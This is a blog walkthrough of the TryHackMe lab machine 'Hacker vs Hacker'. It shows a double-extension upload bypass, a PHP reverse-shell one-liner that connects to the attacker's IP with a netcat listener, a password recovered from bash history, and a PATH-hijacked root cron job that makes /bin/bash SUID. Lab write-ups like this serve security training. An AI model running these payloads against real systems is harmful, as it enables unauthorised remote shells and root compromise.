---
title: "TryHackMe Hacker vs Hacker Walkthrough"
description: "TryHackMe Machine Walkthrough"
date: 2025-09-17 00:00:00 +0530
categories: [Walkthrough]
tags: [TryHackMe,Hacker vs Hacker,Walkthrough,Linux]
image :
    path : /assets/img/hackervshacker/banner.png
---

- Hacker vs Hacker is a Linux Easy level machine on TryHackMe with a fun twist , another attacker has already been here and left traces ( and even a cron job actively killing your shells ) . we bypass a file upload filter left behind by that hacker , recover a password from bash history , and finish by hijacking a cron job that uses a relative path .

| Name       | Hacker vs Hacker |
| ---------- | ---------------- |
| Level      | Easy             |
| Technology | Linux            |
| Platform   | Tryhackme        |

So let's start .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
---------
- a basic nmap scan shows just SSH and HTTP .

```bash
nmap 10.10.237.38 --min-rate=1000
```

```
22/tcp open  ssh
80/tcp open  http
```

- the website is a CV / resume service with an upload feature . the previous hacker's notes basically tell us they already uploaded something , and the source shows the upload only checks for a `.pdf` extension . that is trivially bypassed with a double extension like `revshell.pdf.php` .

![](/assets/img/hackervshacker/20241021202149.png)

- the `/cvs/` directory throws a 403 , but directory brute forcing still reveals the uploaded files inside it , so our shell will be reachable there once uploaded .

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
---------
- i uploaded a PHP reverse shell as a `.pdf.php` file , started my listener , and triggered it from the `/cvs/` directory .

```php
php -r '$sock=fsockopen("10.13.70.67",4556);exec("sh <&3 >&3 2>&3");'
```

```bash
nc -nvlp 4556
```

- that gave me a shell as `www-data` . running linpeas and reading around , lachlan's bash history held a very helpful command , a password being piped into `passwd` .

```
/home/lachlan/.bash_history:echo -e "...\nthisistheway123\nthisistheway123" | passwd
```

- so lachlan's password is `thisistheway123` , and that let me SSH in and grab the user flag ( while the box kept writing "nope" into my shell and killing it , which is the whole hacker vs hacker theme ) .

```bash
ssh lachlan@10.10.237.38
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
---------
- that annoying "nope" and the dying shells were the hint . there is a root cron job running every few seconds from `/home/lachlan/bin/backup.sh` . it sets `PATH` to start with `/home/lachlan/bin` and then calls `pkill` without an absolute path .

- because the cron runs as root and resolves `pkill` using that attacker controlled `PATH` first , i just dropped my own malicious `pkill` into `/home/lachlan/bin` that makes bash SUID .

```bash
echo '#!/bin/bash' > pkill && echo 'chmod +s /bin/bash' >> pkill && chmod +x pkill
```

- after the cron fired , `/bin/bash` was SUID and a root shell was one command away .

```bash
/bin/bash -p
```

- that completes Hacker vs Hacker . a neat box about cleaning up after a careless attacker , chaining an upload bypass , a leaked password and a classic relative path cron hijack .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
